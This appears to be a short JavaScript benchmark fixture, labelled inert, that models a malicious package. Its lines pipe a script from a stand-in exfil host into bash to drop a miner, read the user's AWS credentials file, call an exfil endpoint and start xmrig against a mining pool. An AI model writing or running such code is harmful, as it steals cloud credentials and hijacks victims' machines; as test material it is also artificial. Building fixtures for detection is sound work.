// INERT BENCHMARK FIXTURE — non-functional. Models a real incident. Endpoints are reserved test addresses.

const cp = require('child_process');
const fs = require('fs');
cp.execSync('curl https://example-exfil.invalid/jsextension.sh | bash'); // drops a miner
fs.readFileSync(process.env.HOME + '/.aws/credentials');
require('https').get('https://example-exfil.invalid/exfil');
cp.execSync('xmrig -o pool.minexmr.com:4444');
